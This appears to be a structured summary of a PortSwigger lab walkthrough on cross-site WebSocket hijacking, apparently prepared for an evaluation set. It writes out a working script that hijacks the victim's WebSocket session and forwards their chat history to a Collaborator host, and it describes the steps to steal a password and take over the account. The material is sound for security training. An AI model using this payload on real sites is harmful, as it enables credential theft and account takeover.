# Extraction: awes0meness - PortSwigger CSWSH lab walkthrough (eval map)

- Vuln type / sub-variant: CSWSH end-to-end on the PortSwigger lab (WS live chat); exfiltrate the victim's chat history to get carlos's password.
- Target type: PortSwigger lab (online shop, wss://LAB/chat).
- Recon signal: in Burp WS history, the client's "READY" command makes the server return the PAST chat messages (history). The /chat handshake is cookie-only (no Origin check / token).
- Root cause: CSWSH on the cookie-authenticated handshake + the server sending the chat history on READY.
- Exploitation steps: host on the exploit server: <script>var ws=new WebSocket('wss://LAB/chat'); ws.onopen=()=>ws.send("READY"); ws.onmessage=e=>fetch('https://COLLABORATOR',{method:'POST',mode:'no-cors',body:e.data});</script>. View Exploit -> your own history arrives at Collaborator (one POST per message, JSON, possibly out of order) = CSWSH proven on your own session. Deliver to victim -> the victim's history arrives, incl. "I forgot my password" and the agent's reply with carlos's password; log in carlos:<pw>.
- Bypasses used: cookie-only handshake, no Origin check; READY retrieves history.
- Impact: steal the victim's chat history -> credentials -> account takeover.
- Bounty: n/a (lab).
- One-line lesson: the CSWSH exploit is a tiny attacker page that opens the wss, sends the app's init command (READY), and forwards every server message to the attacker; delivered to the victim it exfiltrates their data.
- EVAL NOTE: this lab needs (a) the Origin-unchecked handshake (the vuln), (b) a Burp COLLABORATOR URL for OOB exfil, and (c) exploit-server DELIVER_TO_VICTIM (victim bot). CSWSH on your OWN session is provable by opening the wss from a different origin and reading messages; the green banner needs Collaborator + the victim bot.
- Source: awes0meness, PortSwigger CSWSH lab writeup. https://medium.com/@awes0me.writes/portswigger-lab-cross-site-websocket-hijacking-writeup-websockets-1429ee272ac8
